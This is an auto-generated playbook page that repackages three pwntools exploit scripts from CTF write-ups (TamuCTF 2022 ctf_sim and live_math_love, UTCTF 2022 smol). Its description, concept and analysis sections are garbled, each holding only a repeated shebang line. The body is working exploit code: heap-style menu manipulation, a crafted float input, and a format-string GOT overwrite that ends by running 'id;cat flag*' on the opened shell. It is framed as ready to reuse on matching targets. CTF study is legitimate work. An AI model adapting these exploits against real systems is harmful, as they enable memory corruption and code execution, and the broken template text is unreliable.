# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D9BC54339131FA3D`
> Repository: nobodyisnobody/write-ups
> Original path: TamuCTF.2022/pwn/CTF.sim/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/TamuCTF.2022/pwn/CTF.sim/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** TamuCTF.2022
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*-

## Concept

!/usr/bin/env python -*- coding: utf-8 -*-

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*-

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'
exe = ELF('./ctf_sim')

p = remote("tamuctf.com", 443, ssl=True, sni="ctf-sim")

p.sendlineafter('> ', '1')
p.sendlineafter('> ', '1')
p.sendlineafter('> ', '0')

p.sendlineafter('> ', '2')
p.sendlineafter('> ', '0')

p.sendlineafter('> ', '3')
p.sendlineafter('> ', '24')
p.sendlineafter('> ', p64(0x404088)*2)

p.sendlineafter('> ', '2')
p.sendlineafter('> ', '0')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF('./live_math_love')

host, port = "{target_ip}", "30674"

p = remote("tamuctf.com", 443, ssl=True, sni="live-math-love")

p.sendafter('> ', '1\n')
p.sendline('0.0E0')
p.send('5.88370753227768297580929328276E-39f ')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF('./smol')

host, port = "pwn.utctf.live", "5004"

p = remote(host,port)

payload = p64(0x404018)+'A'*104+'%4937c%6$hn'
p.sendlineafter('have?\n', payload)
p.sendlineafter('data\n', '123')

p.sendline('id;cat flag*')
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `TamuCTF.2022/pwn/CTF.sim/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/TamuCTF.2022/pwn/CTF.sim/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/TamuCTF.2022/pwn/live_math_love/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/UTCTF.2022/pwn/smol.overflow/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
